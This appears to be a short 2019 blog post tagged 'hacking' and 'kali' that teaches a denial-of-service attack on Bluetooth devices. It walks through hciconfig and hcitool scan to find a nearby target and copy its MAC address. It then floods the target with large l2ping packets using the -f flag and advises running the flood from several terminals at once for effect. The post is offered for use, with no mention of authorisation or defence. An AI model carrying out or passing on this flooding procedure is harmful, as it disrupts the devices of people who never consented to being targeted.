---
title: "DOSing Bluetooth with l2ping!"
date: 2019-06-14
categories: 
  - "usage"
tags: 
  - "bash"
  - "bluetooth"
  - "cli"
  - "geek"
  - "hacking"
  - "hciconfig"
  - "hcitool"
  - "kali"
  - "kernel"
  - "l2ping"
  - "linux"
  - "modules"
  - "terminal"
---

Bluetooth has been around for long time but has recently found a permanent use and that is as a technology that helped manufacturing companies get rid of the Headphone jack!

Ok, onto flooding it! Its simple you just have to send a lot of pings with lots of data in them and viola, here is how to do it.

First, look at all your available bluetooth devices using

```
hciconfig -a
```

If the one you want to use isn't up then use:

```
hciconfig  up
```

To change the name of your bluetooth device use:

```
hciconfig hci0 name
```

To find nearby devices use:

```
hcitool scan
```

From the list choose your target copy its MAC and use:

```
l2ping -i hci0 -s sizeofdatabtpacket -c countofpackstosend -f
```

Other Options:

\-t timeout

\-d delay

\-f for flooding

\-r for reverse ping

You will need to simultaneously  do this from multiple terminals to make it effective.
